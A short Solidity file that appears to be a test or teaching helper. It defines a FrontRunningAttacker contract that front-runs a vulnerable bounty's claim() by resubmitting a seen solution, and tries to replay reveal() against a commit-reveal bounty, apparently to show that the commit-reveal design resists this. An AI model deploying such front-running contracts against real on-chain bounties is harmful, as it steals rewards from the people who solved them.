// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

interface IVulnerableFrontRunningBounty {
    function claim(bytes32 solution) external;
}

interface ISecureCommitRevealBounty {
    function reveal(bytes32 solution, bytes32 salt) external;
}

contract FrontRunningAttacker {
    function frontRun(IVulnerableFrontRunningBounty bounty, bytes32 solution) external {
        bounty.claim(solution);
    }

    function copyReveal(ISecureCommitRevealBounty bounty, bytes32 solution, bytes32 salt) external {
        bounty.reveal(solution, salt);
    }

    receive() external payable {}
}
